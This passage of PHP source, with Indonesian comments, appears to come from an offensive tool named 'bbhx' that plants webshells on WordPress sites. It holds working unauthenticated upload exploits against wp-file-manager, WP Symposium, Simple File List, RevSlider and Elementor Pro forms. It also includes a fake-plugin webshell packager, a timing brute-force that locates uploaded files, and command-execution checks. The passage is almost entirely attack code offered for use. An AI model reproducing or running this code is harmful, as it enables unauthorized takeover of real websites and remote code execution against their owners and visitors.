    $code = preg_replace('/^\s*<\?php\s*/', '', shell_code(), 1); // buang tag open (file plugin sudah punya)
    $main = "<?php\n/**\n * Plugin Name: BBHX Shell\n * Description: bbhx webshell (generated)\n * Version: 1.0\n * Author: bbhx\n */\n" . $code;
    $zipPath = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_plugin.zip';
    if (class_exists('ZipArchive')) {
        @unlink($zipPath);
        $tmpDir = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_plugin_src';
        @mkdir($tmpDir, 0777, true);
        file_put_contents($tmpDir . DIRECTORY_SEPARATOR . 'bbhxshell.php', $main);
        $z = new ZipArchive();
        $z->open($zipPath, ZipArchive::CREATE | ZipArchive::OVERWRITE);
        $z->addFile($tmpDir . DIRECTORY_SEPARATOR . 'bbhxshell.php', 'bbhxshell/bbhxshell.php');
        $z->close();
    } else {
        zip_store_manual($zipPath, [['bbhxshell/bbhxshell.php', $main]]);
    }
    return $zipPath;
}

// ------------------------------------------------------------------ state & verify
function state_file($base) { return sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_state_' . md5($base) . '.json'; }
function load_state($base) {
    $f = state_file($base);
    if (!is_file($f)) return [];
    $j = json_decode((string) file_get_contents($f), true);
    return is_array($j) ? $j : [];
}
function save_state($base, array $s) {
    file_put_contents(state_file($base), json_encode($s, JSON_PRETTY_PRINT));
}

function verify_shell(Http $h, $url) {
    if (!$url) return false;
    $r = $h->request($url . (has($url, '?') ? '&' : '?') . 'bbhx=' . urlencode('echo BBHX_OK'));
    return $r['code'] === 200 && has($r['body'], 'BBHX_OK');
}

function get_rest_nonce(Http $h) {
    $r = $h->request($h->u('/wp-admin/'));
    if ($r['code'] === 200 && preg_match('/"nonce"\s*:\s*"([a-f0-9]+)"/', $r['body'], $m)) return $m[1];
    $r2 = $h->request($h->u('/wp-admin/admin-ajax.php?action=rest-nonce'));
    if ($r2['code'] === 200 && preg_match('/^[a-f0-9]{4,}$/', trim($r2['body']))) return trim($r2['body']);
    return null;
}

// ------------------------------------------------------------------ strategi 1: elFinder (unauth)
/** upload shell ke elFinder; return URL absolut atau null */
function try_elfinder(Http $h, $uploadsUrl, $shellName) {
    $connector = $h->u('/wp-content/plugins/wp-file-manager/lib/php/connector.minimal.php');
    $r = $h->request($connector . '?elFinder=1', http_build_query(['cmd' => 'open', 'target' => '', 'init' => '1']), null, ['Content-Type: application/x-www-form-urlencoded']);
    if ($r['code'] !== 200) return null;
    $j = json_decode($r['body'], true);
    if (!is_array($j) || isset($j['error'])) return null;

    // volume root dari response open: cwd.hash (mis. l1_Lw), cwd.url -> .../lib/php/../files/
    $cwd = $j['cwd'] ?? [];
    $rootHash = $cwd['hash'] ?? '';
    $rootUrl  = $cwd['url'] ?? ($j['options']['url'] ?? '');
    if ($rootHash === '') return null;
    $baseUrl = $rootUrl !== '' ? rtrim($h->abs($rootUrl), '/') . '/' : rtrim($uploadsUrl, '/') . '/';
    dbg("elfinder: root hash=$rootHash url=$baseUrl");

    $upload = function ($target) use ($h, $connector, $shellName) {
        $files = [
            'upload[]' => new CURLFile(local_shell_file(), 'application/x-php', $shellName),
            'target'   => $target,
            'cmd'      => 'upload',
        ];
        $up = $h->request($connector . '?elFinder=1', null, $files);
        $uj = json_decode((string) $up['body'], true);
        if (!is_array($uj)) { dbg('elfinder upload: respons bukan JSON (code ' . $up['code'] . ')'); return null; }
        if (!empty($uj['error'])) dbg('elfinder upload error: ' . json_encode($uj['error']));
        foreach (['added', 'uploaded'] as $k) {
            if (!empty($uj[$k][0]['url'])) return $h->abs($uj[$k][0]['url']);
        }
        return null;
    };

    // 1) upload langsung ke root volume (wp-file-manager <= 6.x: wp-content/plugins/wp-file-manager/lib/files/)
    $url = $upload($rootHash);
    if ($url) return $url;

    // 2) fallback: bikin subfolder bbhx lalu upload ke situ
    $mk = $h->request($connector . '?elFinder=1', http_build_query(['cmd' => 'mkdir', 'name' => 'bbhx', 'target' => $rootHash]), null, ['Content-Type: application/x-www-form-urlencoded']);
    $mj = json_decode((string) $mk['body'], true);
    $newHash = $mj['added'][0]['hash'] ?? '';
    if ($newHash !== '') {
        $url = $upload($newHash);
        if ($url) return $url;
        if (!empty($mj['added'][0]['url'])) return $h->abs($mj['added'][0]['url']) . rawurlencode($shellName);
    }
    return null;
}

// ------------------------------------------------------------------ strategi unauth tambahan

/** upload shell via WP Symposium <= 14.11 (CVE-2014-10021): UploadHandler tanpa validasi ekstensi */
function try_wpsymposium(Http $h, $shellName) {
    $rand = 'bbhx' . bin2hex(random_bytes(5));
    $eps = [
        '/wp-content/plugins/wp-symposium/server/php/index.php',
        '/wp-content/plugins/wp-symposium/mobile-files/server/php/index.php',
    ];
    foreach ($eps as $ep) {
        $epUrl = $h->u($ep);
        $dirUrl = substr($epUrl, 0, strrpos($epUrl, '/') + 1);
        $r = $h->request($epUrl, null, [
            'uploader_uid' => '1',
            'uploader_dir' => './' . $rand . '/', // wajib folder random baru: folder existing dihapus dulu oleh handler
            'uploader_url' => $dirUrl,
            'files[]'      => new CURLFile(local_shell_file(), 'application/x-php', $shellName),
        ]);
        if ($r['code'] !== 200) { dbg("wp-symposium $ep: code " . $r['code']); continue; }
        // upload_dir relatif ./<rand>/ -> ikut cwd PHP: folder script (umum) atau docroot
        $cands = [
            $dirUrl . $rand . '/' . $shellName,
            $h->u('/' . $rand . '/' . $shellName),
        ];
        foreach ($cands as $u) {
            if (verify_shell($h, $u)) return $u;
        }
        dbg('wp-symposium ' . $ep . ': upload tidak terverifikasi (body ' . substr(strip_tags($r['body']), 0, 160) . ')');
    }
    return null;
}

/** upload shell via Simple File List <= 4.2.2 (CVE-2020-36847): .png lolos whitelist -> rename ke .php */
function try_simplefilelist(Http $h) {
    $name = 'bbhx' . bin2hex(random_bytes(5));
    $dir = '/wp-content/uploads/simple-file-list/'; // default plugin (bisa beda kalau admin ganti setting)
    $now = (string) time();
    $up = $h->request($h->u('/wp-content/plugins/simple-file-list/ee-upload-engine.php'), null, [
        'eeSFL_ID'            => '1',
        'eeSFL_FileUploadDir' => $dir,
        'eeSFL_Timestamp'     => $now,
        'eeSFL_Token'         => md5('unique_salt' . $now),
        'file'                => new CURLFile(local_shell_file(), 'image/png', $name . '.png'),
    ]);
    if ($up['code'] !== 200 || !has($up['body'], 'SUCCESS')) {
        dbg('simple-file-list upload: code ' . $up['code'] . ' body ' . substr(strip_tags($up['body']), 0, 140));
        return null;
    }
    $rn = $h->request($h->u('/wp-content/plugins/simple-file-list/ee-file-engine.php'), http_build_query([
        'eeSFL_ID'     => '1',
        'eeFileOld'    => $name . '.png',
        'eeListFolder' => '/',
        'eeFileAction' => 'Rename|' . $name . '.php',
    ]));
    if ($rn['code'] !== 200 || !has($rn['body'], 'SUCCESS')) {
        dbg('simple-file-list rename: code ' . $rn['code'] . ' body ' . substr(strip_tags($rn['body']), 0, 140));
        return null;
    }
    return $h->u($dir . $name . '.php');
}

/** zip utk revslider update_plugin: cuma revslider/<shell> (tanpa revslider.php biar plugin asli gak ketimpa) */
function revslider_zip_file($shellName) {
    $zipPath = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_revslider.zip';
    $ok = zip_store_manual($zipPath, [['revslider/' . $shellName, shell_code()]]);
    return $ok ? $zipPath : null;
}

/** upload shell via RevSlider <= 3.0.95 (CVE-2014-9735): admin-ajax update_plugin tanpa auth */
function try_revslider(Http $h, $shellName) {
    $zip = revslider_zip_file($shellName);
    if (!$zip) return null;
    $r = $h->request($h->u('/wp-admin/admin-ajax.php'), null, [
        'action'        => 'revslider_ajax_action',
        'client_action' => 'update_plugin',
        'update_file'   => new CURLFile($zip, 'application/zip', 'revslider.zip'),
    ]);
    // sukses: body memuat "Update in progress" (walau abis itu error "Wrong update extracted folder", zip sudah terlanjur diekstrak)
    if ($r['code'] !== 200 || !has($r['body'], 'Update in progress')) {
        dbg('revslider: code ' . $r['code'] . ' body ' . substr(strip_tags($r['body']), 0, 140));
        return null;
    }
    return $h->u('/wp-content/plugins/revslider/temp/update_extract/revslider/' . $shellName);
}

// ------------------------------------------------------------------ strategi unauth: Elementor Pro / PRO Elements (CVE-2026-32475)
// Form widget Elementor (Elementor Pro / PRO Elements <= 4.2.1), field File Upload non-required.
// Upload multipart dgn 2 file utk field yg sama:
//   index 0 = file kosong (filename="")  -> UPLOAD_ERR_NO_FILE
//   index 1 = payload .php
// Bug di modules/forms/fields/upload.php validation():
//   if (!$required && UPLOAD_ERR_NO_FILE === err) return;   <- harusnya continue
//   -> file index 1 belum divalidasi tapi validation() langsung selesai; process_field() skip yg
//      error lalu move yg payload ke wp-content/uploads/elementor/forms/<uniqid>.php.
// Nama file = uniqid().'.'.ext (tidak bisa dikontrol) -> dicari via timing brute-force:
//   uniqid() = sprintf('%08x%05x', sec, usec) dan selalu terjadi SEBELUM response diterima.

/** ambil nilai atribut HTML (name="..." / name='...' / name=nilai) */
function bbhx_attr($tag, $name, $default = null) {
    if (!preg_match('/(?:\s|^)' . preg_quote($name, '/') . '\s*=\s*(?:"([^"]*)"|\'([^\']*)\'|([^\s"\'>]+))/i', $tag, $m)) return $default;
    $v = '';
    foreach ([1, 2, 3] as $i) {
        if (isset($m[$i]) && $m[$i] !== '') { $v = $m[$i]; break; }
    }
    return html_entity_decode($v, ENT_QUOTES, 'UTF-8');
}

/** atribut boolean (mis. required / checked / selected / multiple) */
function bbhx_has_attr($tag, $name) {
    return (bool) preg_match('/(?:\s|^)' . preg_quote($name, '/') . '(?=[\s=\/>])/i', $tag);
}

/** nilai dummy yg masuk akal utk field non-file (biar validasi required field lain lolos) */
function bbhx_dummy_value($type, $name, $current = '') {
    if ($current !== '') return $current;
    $n = strtolower($name);
    if ($type === 'email' || strpos($n, 'email') !== false || strpos($n, 'mail') !== false) return 'bbhx@example.com';
    if ($type === 'url' || strpos($n, 'url') !== false || strpos($n, 'website') !== false || strpos($n, 'situs') !== false) return 'https://example.com';
    if ($type === 'number') return '1';
    if ($type === 'tel' || strpos($n, 'phone') !== false || strpos($n, 'telp') !== false || strpos($n, 'whatsapp') !== false) return '081234567890';
    if ($type === 'time') return '12:00';
    if ($type === 'date') return date('Y-m-d');
    if ($type === 'password') return 'Bbhx#2026!';
    return 'bbhx';
}

/** kandidat form Elementor (post_id, form_id, field upload, isian field lain) dari HTML satu halaman */
function pe_parse_forms($html, $pageUrl) {
    $out = [];
    if (!preg_match_all('/<form\b([^>]*)>(.*?)<\/form>/is', $html, $fm, PREG_SET_ORDER)) return $out;

    // nilai <select>: opsi selected / opsi pertama
    $selectVals = [];
    if (preg_match_all('/<select\b([^>]*)>(.*?)<\/select>/is', $html, $sm, PREG_SET_ORDER)) {
        foreach ($sm as $s) {
            $name = bbhx_attr('<select ' . $s[1] . '>', 'name');
            if ($name === null || $name === '') continue;
            $val = ''; $first = '';
            if (preg_match_all('/<option\b[^>]*>/i', $s[2], $om)) {
                foreach ($om[0] as $otag) {
                    $v = (string) bbhx_attr($otag, 'value', '');
                    if ($first === '' && $v !== '') $first = $v;
                    if (bbhx_has_attr($otag, 'selected')) { $val = $v; break; }
                }
            }
            $selectVals[$name] = $val !== '' ? $val : $first;
        }
    }

    foreach ($fm as $f) {
        if (!preg_match('/(?:\s|^)class\s*=\s*["\'][^"\']*\belementor-form\b/i', $f[1])) continue;
        $inner = $f[2];
        $meta = []; $fields = []; $uploads = [];
        if (preg_match_all('/<(input|textarea|select)\b[^>]*>/i', $inner, $tm, PREG_SET_ORDER)) {
            foreach ($tm as $t) {
                $tag = $t[0]; $kind = strtolower($t[1]);
                $name = bbhx_attr($tag, 'name');
                if ($name === null || $name === '') continue;
                if (in_array($name, ['post_id', 'form_id', 'queried_id'], true)) { $meta[$name] = (string) bbhx_attr($tag, 'value', ''); continue; }
                if (!preg_match('/^form_fields\[([^\]]+)\]/', $name, $nm)) continue;
                $id = $nm[1];
                if ($kind === 'input') {
                    $type = strtolower((string) bbhx_attr($tag, 'type', 'text'));
                    if ($type === 'file') {
                        $uploads[] = ['field' => $id, 'required' => bbhx_has_attr($tag, 'required')];
                        continue;
                    }
                    if (in_array($type, ['submit', 'button', 'image', 'reset'], true)) continue;
                    if (preg_match('/display\s*:\s*none/i', (string) bbhx_attr($tag, 'style', ''))) continue; // honeypot: jangan diisi
                    if ($type === 'hidden') { if (!isset($fields[$name])) $fields[$name] = (string) bbhx_attr($tag, 'value', ''); continue; }
                    if ($type === 'radio' || $type === 'checkbox') {
                        $v = (string) bbhx_attr($tag, 'value', '1');
                        if (!isset($fields[$name]) || bbhx_has_attr($tag, 'checked')) $fields[$name] = $v !== '' ? $v : '1';
                        continue;
                    }
                    $val = (string) bbhx_attr($tag, 'value', '');
                    if (bbhx_has_attr($tag, 'required') || $val !== '') {
                        if (!isset($fields[$name]) || $fields[$name] === '') $fields[$name] = bbhx_dummy_value($type, $name, $val);
                    }
                } elseif ($kind === 'textarea') {
                    if (bbhx_has_attr($tag, 'required') && !isset($fields[$name])) $fields[$name] = 'bbhx';
                } elseif (!isset($fields[$name]) && isset($selectVals[$name])) {
                    $fields[$name] = $selectVals[$name];
                }
            }
        }
        if (!$uploads) continue;
        $formId = $meta['form_id'] ?? ''; $postId = $meta['post_id'] ?? '';
        $pick = null;
        foreach ($uploads as $u) { if (empty($u['required'])) { $pick = $u; break; } }
        $post = [
            'action'     => 'elementor_pro_forms_send_form',
            'post_id'    => $postId,
            'form_id'    => $formId,
            'queried_id' => ($meta['queried_id'] ?? '') !== '' ? $meta['queried_id'] : $postId,
            'referrer'   => $pageUrl,
        ] + $fields;
        $out[] = [
            'page' => $pageUrl, 'post_id' => $postId, 'form_id' => $formId,
            'field' => $pick['field'] ?? $uploads[0]['field'],
            'upload_required' => $pick === null,
            'post' => $post,
        ];
    }
    return $out;
}

/** fetch halaman sekali aja per URL (dipakai discovery form; bisa dipanggil beberapa modul) */
function bbhx_fetch_page(Http $h, $url) {
    static $cache = [];
    $key = (string) $url;
    if (!array_key_exists($key, $cache)) $cache[$key] = $h->request($key);
    return $cache[$key];
}

/** daftar URL halaman yg mungkin memuat form Elementor (home, REST pages/posts, link homepage, sitemap) */
function bbhx_page_urls(Http $h, $max = 40) {
    $urls = [];
    $add = function ($u) use (&$urls, $h, $max) {
        if (count($urls) >= $max) return;
        $u = html_entity_decode(trim((string) $u), ENT_QUOTES, 'UTF-8');
        if ($u === '') return;
        if (starts_with($u, '/')) $u = $h->abs($u);
        if (!preg_match('#^https?://#i', $u)) return;
        $hp = parse_url($h->base); $up = parse_url($u);
        if (strcasecmp($hp['host'] ?? '', $up['host'] ?? '') !== 0) return;
        if (preg_match('#/(wp-admin|wp-content|wp-includes|wp-json|wp-login\.php|xmlrpc\.php|feed)(/|$|\?)#i', $u)) return;
        $urls[$u] = true;
    };
    $add($h->base . '/');
    foreach (['pages' => 30, 'posts' => 10] as $type => $n) {
        foreach (['/?rest_route=/wp/v2/' . $type, '/wp-json/wp/v2/' . $type] as $ep) {
            $sep = has($ep, '?') ? '&' : '?';
            $r = $h->request($h->u($ep . $sep . 'per_page=' . $n . '&_fields=id,link'));
            if ($r['code'] !== 200) continue;
            $j = json_decode($r['body'], true);
            if (!is_array($j)) continue;
            foreach ($j as $p) { if (!empty($p['link'])) $add($p['link']); }
            break; // endpoint ini jalan
        }
    }
    if (count($urls) <= 1) {
        // REST mati/diblok -> fallback: link internal di homepage + sitemap
        $home = bbhx_fetch_page($h, $h->base . '/');
        if (preg_match_all('/href=["\']([^"\']+)["\']/i', $home['body'], $m)) {
            foreach ($m[1] as $u) $add($u);
        }
        foreach (['/wp-sitemap.xml', '/sitemap.xml', '/sitemap_index.xml'] as $sm) {
            $r = $h->request($h->u($sm));
            if ($r['code'] === 200 && has($r['body'], '<loc>')) {
                if (preg_match_all('#<loc>\s*([^<\s]+)\s*</loc>#i', $r['body'], $m)) {
                    foreach ($m[1] as $u) $add($u);
                }
                break;
            }
        }
    }
    return array_keys($urls);
}

/** kirim submit form Elementor; $files = ['form_fields[file][1]' => CURLFile|CURLStringFile, ...] */
function pe_send(Http $h, array $cand, array $files) {
    $fields = $cand['post'];
    foreach ($files as $k => $v) $fields[$k] = $v;
    $r = $h->request($h->u('/wp-admin/admin-ajax.php'), null, $fields);
    $j = json_decode((string) $r['body'], true);
    $res = ['ok' => false, 'errors' => [], 'message' => '', 't0' => $r['t0'], 't1' => $r['t1'], 'code' => $r['code']];
    if (is_array($j)) {
        $d = $j['data'] ?? [];
        $res['ok'] = !empty($j['success']);
        $errs = is_array($d['errors'] ?? null) ? $d['errors'] : [];
        // Elementor ngirim noise {"":""} tiap validasi gagal (add_error(null) di ajax_send_form) -> buang
        foreach ($errs as $ek => $ev) if ((string) $ek === '' && (string) $ev === '') unset($errs[$ek]);
        $res['errors'] = $errs;
        $res['message'] = (string) ($d['message'] ?? '');
    } else {
        $res['message'] = 'respons bukan JSON (code ' . $r['code'] . '): ' . substr(strip_tags((string) $r['body']), 0, 100);
    }
    return $res;
}

/** microsecond epoch -> 13 hex ala uniqid(): sprintf('%08x%05x', sec, usec) */
function pe_us_hex($us) {
    $us = (int) $us;
    return sprintf('%08x%05x', intdiv($us, 1000000), $us % 1000000);
}

/** kebalikan pe_us_hex: '6b336b9054fd9' -> microsecond epoch (null kalau bukan 13 hex) */
function pe_hex_us($hex) {
    if (!preg_match('/^[0-9a-f]{13}$/i', (string) $hex)) return null;
    return hexdec(substr($hex, 0, 8)) * 1000000 + hexdec(substr($hex, 8, 5));
}

/**
 * Probe kandidat nama file <uniqid>.<ext> paralel (curl_multi). $next(): microsecond epoch berikutnya / null.
 * Hit kalau body memuat 'BBHX_OK' (shell tereksekusi) atau penanda source shell (file ada tapi tidak dieksekusi).
 */
function pe_probe_seq(Http $h, $base, $ext, $conc, $limit, $deadline, callable $next) {
    $mh = curl_multi_init();
    $active = []; $probed = 0; $done = 0; $codes = []; $hit = null; $exec = false;
    $query = '?bbhx=' . rawurlencode('echo BBHX_OK');
    $mk = function ($us) use ($h, $base, $ext, $query) {
        $ch = curl_init(rtrim($base, '/') . '/' . pe_us_hex($us) . '.' . $ext . $query);
        curl_setopt_array($ch, [
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_TIMEOUT        => 10,
            CURLOPT_CONNECTTIMEOUT => 5,
            CURLOPT_FOLLOWLOCATION => false,
            CURLOPT_USERAGENT      => $h->ua,
            CURLOPT_ENCODING       => '',
            CURLOPT_SSL_VERIFYPEER => false,
            CURLOPT_SSL_VERIFYHOST => 0,
        ]);
        return $ch;
    };
    $fill = function () use (&$active, &$probed, $mh, $conc, $limit, $deadline, $next, $mk) {
        while (count($active) < $conc && $probed < $limit) {
            if (microtime(true) > $deadline) return;
            $us = $next();
            if ($us === null) return;
            $ch = $mk($us);
            curl_multi_add_handle($mh, $ch);
            $active[spl_object_id($ch)] = $ch;
            $probed++;
        }
    };
    $start = microtime(true); $lastLog = $start;
    $fill();
    do {
        curl_multi_exec($mh, $running);
        while ($info = curl_multi_info_read($mh)) {
            $ch = $info['handle']; $id = spl_object_id($ch);
            unset($active[$id]);
            $done++;
            if ($info['result'] === CURLE_OK) {
                $code = (int) curl_getinfo($ch, CURLINFO_RESPONSE_CODE);
                $body = (string) curl_multi_getcontent($ch);
                $codes[$code] = ($codes[$code] ?? 0) + 1;
                if ($code === 200 && $hit === null) {
                    if (has($body, 'BBHX_OK')) {
                        $hit = preg_replace('/\?.*$/', '', (string) curl_getinfo($ch, CURLINFO_EFFECTIVE_URL));
                        $exec = true;
                    } elseif (has($body, 'bbhx webshell') || has($body, 'semua exec function disabled')) {
                        $hit = preg_replace('/\?.*$/', '', (string) curl_getinfo($ch, CURLINFO_EFFECTIVE_URL));
                    }
                }
            }
            curl_multi_remove_handle($mh, $ch);
        }
        if ($hit !== null || microtime(true) > $deadline) break;
        $fill();
        if ($active && curl_multi_select($mh, 0.05) === -1) usleep(1000);
        $now = microtime(true);
        if ($hit === null && $now - $lastLog >= 4.0) {
            $lastLog = $now;
            dim(sprintf('probe timing %d/%d (%.0f req/s, %.0f dtk)', $done, $limit, $done / max(0.001, $now - $start), $now - $start));
        }
    } while ($active || $done < $probed);
    foreach ($active as $ch) curl_multi_remove_handle($mh, $ch);
    curl_multi_close($mh);
    return ['hit' => $hit, 'exec' => $exec, 'probed' => $done, 'codes' => $codes, 'secs' => microtime(true) - $start];
}

/**
 * Cari file <uniqid>.<ext> hasil upload.
 * Fase 1 (utama): uniqid() selalu terjadi SEBELUM response diterima -> scan MUNDUR dari T1 - 1ms.
 *   Biaya probe = (sisa kerja server setelah uniqid + perjalanan balik network) - 1ms.
 *   Di lab: sisa kerja ~8.7ms -> ~8.700 probe (~8 dtk pada ~1.100 req/s).
 * Fase 2 (cadangan): melebar dari estimasi kalibrasi (T0 exploit + durasi request kalibrasi),
 *   berguna kalau form punya action lambat setelah upload (mis. email SMTP) shg T1 jauh di belakang uniqid().
 */
function pe_timing_search(Http $h, $base, $ext, $t1, $calUs, array $opts) {
    $max = max(1000, (int) ($opts['pe_max'] ?? 150000));
    $conc = max(1, min(100, (int) ($opts['pe_conc'] ?? 40)));
    $deadline = microtime(true) + max(5, (int) ($opts['pe_time'] ?? 180));

    $budget1 = (int) ceil($max * 0.65);
    $hi1 = (int) floor(((float) $t1 - 0.001) * 1000000);
    $lo1 = $hi1 - $budget1 + 1;
    $cur = $hi1;
    $r = pe_probe_seq($h, $base, $ext, $conc, $budget1, $deadline, function () use (&$cur, $lo1) {
        return $cur >= $lo1 ? $cur-- : null;
    });
    if ($r['hit'] !== null) return $r;

    $left = $max - $r['probed'];
    if ($left > 0 && $calUs > 0 && microtime(true) < $deadline) {
        $k = 0; $cap = $left * 4 + 16;
        $r2 = pe_probe_seq($h, $base, $ext, $conc, $left, $deadline, function () use (&$k, $cap, $calUs, $lo1, $hi1) {
            while ($k < $cap) {
                $off = ($k % 2 === 1) ? -intdiv($k + 1, 2) : intdiv($k, 2); // 0, -1, +1, -2, +2, ...
                $k++;
                $us = $calUs + $off;
                if ($us >= $lo1 && $us <= $hi1) continue; // sudah diprobe di fase 1
                return $us;
            }
            return null;
        });
        $r2['probed'] += $r['probed'];
        $r2['codes'] = $r['codes'] + $r2['codes'];
        return $r2;
    }
    return $r;
}

/** file sudah terupload oleh request $sent -> cari namanya via timing, lalu cek eksekusi */
function pe_finish_upload(Http $h, array $sent, $calibDur, $ext, array $opts) {
    $t0 = (float) $sent['t0']; $t1 = (float) $sent['t1'];
    $base = $h->u('/wp-content/uploads/elementor/forms/');
    $calUs = $calibDur > 0 ? (int) round(($t0 + (float) $calibDur) * 1000000) : 0;
    info(sprintf('upload sukses (request %.0f ms) -> cari nama file <uniqid>.%s via timing...', ($t1 - $t0) * 1000, $ext));
    $res = pe_timing_search($h, $base, $ext, $t1, $calUs, $opts);
    $rate = $res['probed'] / max(0.001, $res['secs']);
    if ($res['hit'] === null) {
        $codes = [];
        foreach ($res['codes'] as $c => $n) $codes[] = "HTTP $c x$n";
        warn(sprintf('nama file tidak ketemu setelah %d probe (%.1f dtk, %.0f req/s; %s)', $res['probed'], $res['secs'], $rate, implode(', ', $codes) ?: 'tidak ada respons'));
        dim('coba naikkan --pe-max / --pe-time, atau turunkan --pe-conc kalau target lambat');
        return ['status' => 'notfound', 'probed' => $res['probed']];
    }
    $url = $res['hit'];
    record('pe_upload', [
        'ext'    => $ext,
        'status' => !empty($res['exec']) ? 'shell' : 'found-noexec',
        'url'    => $url,
        'probes' => $res['probed'],
        'secs'   => round($res['secs'], 1),
    ]);
    if (!empty($res['exec'])) {
        ok(sprintf('file ketemu & tereksekusi: %s (%d probe, %.1f dtk, %.0f req/s)', $url, $res['probed'], $res['secs'], $rate));
        return ['status' => 'shell', 'url' => $url, 'probed' => $res['probed']];
    }
    warn(sprintf('file ketemu TAPI tidak dieksekusi sebagai PHP: %s (%d probe, %.1f dtk)', $url, $res['probed'], $res['secs']));
    dim('server membalas isi/source file, bukan hasil eksekusi (ekstensi tidak dipetakan ke PHP handler?)');
    return ['status' => 'found_noexec', 'url' => $url, 'probed' => $res['probed']];
}

/**
 * Modul unauth PRO Elements / Elementor Pro (CVE-2026-32475).
 * $knownPatched = true kalau versi terdeteksi > 4.2.1 (langsung arahkan ke kredensial, kecuali --pe-alt).
 */
function try_proelements(Http $h, $shellName, array $opts, $knownPatched = false) {
    if (!class_exists('CURLStringFile')) { warn('pro-elements: butuh PHP 8.1+ (CURLStringFile tidak tersedia)'); return null; }
    $ext = strtolower((string) pathinfo($shellName, PATHINFO_EXTENSION));
    if ($ext === '') { $shellName .= '.php'; $ext = 'php'; }
    $baseName = pathinfo($shellName, PATHINFO_FILENAME) ?: 'bbhx';
    $payload = local_shell_file();
    $mime = 'application/x-php';

    $alt = false;
    if ($knownPatched) {
        warn('plugin terdeteksi versi > 4.2.1 -> sudah ditambal utk CVE-2026-32475 (unauth upload via form)');
        if (empty($opts['pe_alt'])) {
            dim('jalur unauth form dilewati; pakai kredensial (-U/-P) utk pasang shell (atau --pe-alt utk coba ekstensi alternatif)');
            return null;
        }
        $alt = true;
        info('--pe-alt aktif: coba upload biasa dgn ekstensi PHP alternatif (php8/php9/php10) yg mungkin diizinkan file_types admin...');
    }

    $pages = bbhx_page_urls($h);
    dbg('pro-elements: ' . count($pages) . ' halaman kandidat');
    $seen = []; $tried = 0; $reason = ''; $sawForm = false; $sawRequired = false;
    foreach ($pages as $pu) {
        $r = bbhx_fetch_page($h, $pu);
        if ($r['code'] !== 200) continue;
        foreach (pe_parse_forms($r['body'], $pu) as $c) {
            if ($c['post_id'] === '' || $c['form_id'] === '') continue;
            $key = $c['form_id'] . '|' . $c['field'];
            if (isset($seen[$key])) continue;
            $seen[$key] = true; $sawForm = true;
            $f = $c['field'];
            if ($tried >= 8) break 2;
            if (!$alt) {
                if (!empty($c['upload_required'])) { $sawRequired = true; $reason = 'field upload di form ' . $c['form_id'] . ' wajib diisi (required)'; continue; }
                $tried++;
                info('coba form Elementor: post_id=' . $c['post_id'] . ' form_id=' . $c['form_id'] . ' field=' . $f . ' @ ' . $pu);
                // 1) kalibrasi: payload doang (tanpa file kosong). Utk .php harusnya ditolak "not allowed".
                $cal = pe_send($h, $c, ['form_fields[' . $f . '][1]' => new CURLFile($payload, $mime, $shellName)]);
                $calDur = (float) $cal['t1'] - (float) $cal['t0'];
                $res = null;
                if ($cal['ok']) {
                    // .php ternyata diizinkan file_types -> request kalibrasi ini sendiri yg mengupload
                    $res = pe_finish_upload($h, $cal, $calDur, $ext, $opts);
                } else {
                    $errs = $cal['errors']; $ferr = (string) ($errs[$f] ?? ''); unset($errs[$f]);
                    if ($errs) {
                        $reason = 'field lain error: ' . json_encode($errs, JSON_UNESCAPED_UNICODE);
                    } elseif (stripos($ferr, 'not allowed') === false) {
                        $reason = 'kalibrasi ditolak: ' . substr($ferr !== '' ? $ferr : $cal['message'], 0, 140);
                    } else {
                        // 2) exploit: [0] = file kosong (filename=""), [1] = payload
                        $e = pe_send($h, $c, [
                            'form_fields[' . $f . '][0]' => new CURLStringFile('', '', 'application/octet-stream'),
                            'form_fields[' . $f . '][1]' => new CURLFile($payload, $mime, $shellName),
                        ]);
                        if ($e['ok']) {
                            $res = pe_finish_upload($h, $e, $calDur, $ext, $opts);
                        } else {
                            $errs = $e['errors']; $ferr = (string) ($errs[$f] ?? ''); unset($errs[$f]);
                            if ($errs) {
                                $reason = 'exploit: field lain error: ' . json_encode($errs, JSON_UNESCAPED_UNICODE);
                            } elseif (stripos($ferr, 'not allowed') !== false) {
                                $reason = 'exploit ditolak "This file type is not allowed." -> perilaku versi patched (return sudah jadi continue)';
                                if (!empty($opts['pe_alt'])) { info('coba varian ekstensi alternatif (--pe-alt)...'); $alt = true; }
                            } elseif (stripos($ferr, 'No file was uploaded') !== false) {
                                $sawRequired = true; $reason = 'field upload wajib diisi (required) -> bypass gagal';
                            } else {
                                $reason = 'exploit gagal: ' . substr($ferr !== '' ? $ferr : $e['message'], 0, 140);
                            }
                        }
                    }
                }
                if ($res !== null) return $res['status'] === 'shell' ? $res['url'] : null;
                dim('form ' . $c['form_id'] . ' belum berhasil: ' . $reason);
                continue;
            }

            // ---- mode alt (versi patched): upload biasa; cuma lolos kalau file_types field memuat ekstensi PHP non-blacklist
            $tried++;
            info('coba form Elementor (alt ext): post_id=' . $c['post_id'] . ' form_id=' . $c['form_id'] . ' field=' . $f . ' @ ' . $pu);
            $cal = pe_send($h, $c, ['form_fields[' . $f . ']' => new CURLFile($payload, 'application/octet-stream', $baseName . '.bbhxz')]);
            if ($cal['ok']) { $reason = 'kalibrasi .bbhxz malah diterima (aneh) -> skip'; continue; }
            $ferr = (string) ($cal['errors'][$f] ?? '');
            if (stripos($ferr, 'not allowed') === false) { $reason = 'kalibrasi ditolak: ' . substr($ferr !== '' ? $ferr : $cal['message'], 0, 140); continue; }
            $calDur = (float) $cal['t1'] - (float) $cal['t0'];
            $res = null; $reason = '';
            foreach (['php8', 'php9', 'php10'] as $aext) {
                $up = pe_send($h, $c, ['form_fields[' . $f . ']' => new CURLFile($payload, $mime, $baseName . '.' . $aext)]);
                if ($up['ok']) {
                    info('field menerima ekstensi .' . $aext . ' (file_types admin longgar) -> cari file & cek eksekusi...');
                    $res = pe_finish_upload($h, $up, $calDur, $aext, $opts);
                    break;
                }
                $ferr = (string) ($up['errors'][$f] ?? '');
                if (stripos($ferr, 'not allowed') !== false) { dbg('pro-elements alt: .' . $aext . ' ditolak (tidak ada di file_types)'); continue; }
                $reason = 'upload .' . $aext . ' gagal: ' . substr($ferr !== '' ? $ferr : $up['message'], 0, 140);
                break;
            }
            if ($res !== null) return $res['status'] === 'shell' ? $res['url'] : null;
